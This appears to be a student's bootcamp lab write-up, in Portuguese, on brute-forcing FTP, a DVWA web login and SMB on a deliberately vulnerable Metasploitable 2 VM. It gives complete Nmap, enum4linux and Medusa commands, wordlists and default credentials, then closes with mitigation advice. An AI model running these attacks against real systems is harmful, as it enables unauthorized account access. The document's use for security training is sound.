# desafio-dio-brute-force-medusa
Documentação do desafio prático de ataque de força bruta com Medusa e Kali Linux (Bootcamp Santander Cibersegurança - DIO)

# Simulação de Ataque de Força Bruta com Medusa e Kali Linux

Documentação prática dos testes de segurança realizados em ambiente controlado utilizando VirtualBox, Kali Linux, Metasploitable 2 e a ferramenta Medusa. Os testes abrangem força bruta em FTP, automação em formulário web (DVWA) e password spraying em SMB com enumeração de usuários.

Todos os procedimentos abaixo foram executados exclusivamente em laboratório isolado (rede Host-Only), para fins de estudo em cibersegurança. As capturas de tela dos testes estão disponíveis na pasta `/images` deste repositório.

## Descrição do Desafio

- Configurar o ambiente: duas VMs (Kali Linux e Metasploitable 2) no VirtualBox com rede interna (host-only).
- Executar ataques simulados: força bruta em FTP, automação de tentativas em formulário web (DVWA) e password spraying em SMB com enumeração de usuários.
- Documentar os testes: wordlists simples, comandos utilizados, validação de acessos e recomendações de mitigação.

## 1. Configuração do Ambiente

Iniciei com o download e a instalação do VirtualBox. Em seguida, instalei duas máquinas virtuais:

- Kali Linux (`kali-linux-2026.3-virtualbox-amd64`), uma distribuição já preparada com diversas ferramentas úteis para a área de segurança e pentest.
- Metasploitable 2, uma máquina virtual Linux baseada no Ubuntu, propositalmente cheia de falhas de segurança para uso em estudos.

Logo após a instalação, criei um snapshot em ambas as máquinas para garantir um ponto de restauração caso precisasse voltar ao estado inicial.

Para que o Kali Linux conseguisse enxergar a máquina vulnerável, alterei a configuração de rede das duas VMs. Cliquei com o botão direito em cada máquina virtual, fui em Configurações > Expert > Rede e troquei o modo da placa de rede de "NAT" para "Placa de rede exclusiva de hospedeiro (host-only)".

### Verificação de conectividade

Na máquina Metasploitable 2, executei o comando abaixo para descobrir o IP:

```bash
ip a
```

O IP obtido foi `192.168.56.103`.

Com esse endereço, fui até o Kali Linux e testei a comunicação entre as máquinas com o `ping`:

```bash
ping -c 3 192.168.56.103
```

Obtive retorno positivo nos 3 pacotes enviados (0% de perda), confirmando que o Kali estava enxergando o Metasploitable 2 na rede isolada.

## 2. Enumeração de Serviços com Nmap

Antes de iniciar os testes de força bruta em FTP, fiz a enumeração para descobrir quais serviços estavam disponíveis no alvo usando o Nmap:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.103
```

Nesse comando, o parâmetro `-sV` busca identificar a versão do serviço que está rodando, e `-p 21,22,80,445,139` define as portas mais comuns para o escaneamento.

O retorno mostrou as portas abertas e suas respectivas versões:

- `21/tcp` (ftp): vsftpd 2.3.4
- `22/tcp` (ssh): OpenSSH 4.7p1
- `80/tcp` (http): Apache httpd 2.2.8
- `139/tcp` e `445/tcp` (smb): Samba smbd 3.X - 4.X

Saber a versão específica de cada serviço aumenta o risco de vulnerabilidade, porque facilita identificar falhas conhecidas daquela versão.

## 3. Força Bruta em FTP

Primeiro, confirmei que o serviço FTP estava ativo e respondendo:

```bash
ftp 192.168.56.103
```

Depois de obter o retorno do servidor, criei duas wordlists simples com possíveis usuários e senhas:

```bash
echo -e "user\nmsfadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Em seguida, rodei o Medusa apontando para o IP do Metasploitable 2, passando os arquivos de usuários e senhas, o módulo `ftp` e 6 threads simultâneas:

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ftp -t 6
```

O Medusa testa as combinações e informa quando encontra um par válido. Com as credenciais descobertas, voltei ao comando anterior para validar o acesso:

```bash
ftp 192.168.56.103
```

Dessa vez, consegui acessar o servidor FTP com sucesso.

## 4. Automação de Tentativas em Formulário Web (DVWA)

Seguindo para o teste em formulário web, acessei a página local do DVWA:

`http://192.168.56.103/dvwa/login.php`

Ao abrir a página de login, entrei no DevTools do navegador e, na aba de rede (Network), observei os parâmetros esperados pelo servidor no envio do formulário (`username`, `password` e `Login`).

Utilizando as mesmas wordlists (`users.txt` e `pass.txt`), executei o Medusa com o módulo `http`:

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m FAIL:'Login failed' -t 6
```

De forma automática, o Medusa substitui `^USER^` e `^PASS^` pelos valores dos arquivos `.txt` a cada tentativa, usando a mensagem `Login failed` para reconhecer quando a combinação está errada. Com os retornos positivos obtidos, consegui acessar a página web com sucesso.

## 5. Password Spraying em SMB com Enumeração de Usuários

O SMB (Server Message Block) é um protocolo cliente-servidor usado em redes internas (LAN) para compartilhamento de arquivos e recursos. Ele é muito comum no Windows por ser nativo, mas também roda no Linux por meio de implementações como o Samba.

O cenário simulado foi o de um acesso prévio a uma rede interna (por exemplo, após phishing ou outro vetor inicial) onde havia um servidor SMB ativo. Antes de testar senhas, o objetivo foi identificar usuários reais para aplicar o password spraying — uma técnica que testa poucas senhas comuns em vários usuários. Diferente de testar várias senhas em uma única conta (o que costuma gerar bloqueio rápido e levantar suspeitas), o password spraying é mais discreto e eficaz quando há senhas fracas.

### Enumeração com enum4linux

Para listar os usuários do sistema, usei o `enum4linux`:

```bash
enum4linux -a 192.168.56.103 | tee enum4_output.txt
```

O parâmetro `-a` ativa todas as técnicas de enumeração, e o `tee enum4_output.txt` salva a saída no arquivo enquanto mostra o resultado no terminal.

### Wordlists e ataque com Medusa

Com os usuários encontrados, criei as listas específicas para o teste em SMB:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Em seguida, executei o Medusa com o módulo `smbnt`:

```bash
medusa -h 192.168.56.103 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

A ferramenta encontrou uma combinação válida para o usuário `msfadmin` com a senha `msfadmin` (`SUCCESS (ADMIN$ - Access Allowed)`).

### Validação do acesso

Para confirmar as credenciais obtidas, utilizei o `smbclient`:

```bash
smbclient -L //192.168.56.103 -U msfadmin
```

O acesso funcionou e listou os compartilhamentos disponíveis (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e `msfadmin`).

## Reflexão e Recomendações

Com esses testes na prática, fica claro como o uso de senhas fortes — combinando caracteres especiais, letras maiúsculas, minúsculas e números — faz diferença para diminuir as chances de uma senha estar presente em wordlists comuns. Também é importante ativar camadas extras de segurança, como autenticação em duas etapas, já que isso dificultaria bastante o acesso mesmo que uma credencial fosse descoberta. Por fim, vale manter atenção constante para não deixar portas abertas sem necessidade na rede e buscar manter sistemas e ferramentas sempre atualizados.
